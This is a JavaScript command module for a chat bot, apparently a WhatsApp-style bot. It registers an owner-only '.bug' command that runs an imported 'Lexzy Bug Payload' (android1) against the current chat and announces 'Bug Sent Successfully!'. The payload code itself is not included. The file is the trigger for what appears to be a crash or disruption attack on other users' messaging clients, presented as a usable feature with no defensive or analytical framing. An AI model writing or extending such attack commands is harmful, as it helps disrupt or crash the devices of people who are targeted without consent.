'use strict';
const { needOwner } = require('../lib/core');
const { registerCommand } = require('../lib/registry');
const { android1 } = require('./android1'); 

registerCommand({
  name: ['bug'],
  category: 'owner',
  ownerOnly: true,
  description: 'Execute Lexzy Bug Payload',
  usage: '.bug',

  handler: async (ctx) => {
    if (!(await needOwner(ctx))) return;

    try {
      const sock = ctx.sock;
      
      // Connection check
      if (!sock || !sock.user) {
        return ctx.reply('❌ Bot disconnected.');
      }

      // Target is the current chat/group ID
      const target = ctx.chat; 

      // Immediate acknowledgement
      await ctx.reply('🚀 Sending Payloads...');

      // Run the bug logic
      await android1(sock, target);

      // Send final success message
      await ctx.reply('✅ Bug Sent Successfully!');

    } catch (error) {
      console.error('[BUG HANDLER]', error);
      try {
         await ctx.reply(`❌ Error: ${error.message}`);
      } catch(e) {
         console.log("Could not even send error reply");
      }
    }
  }
});

module.exports = {};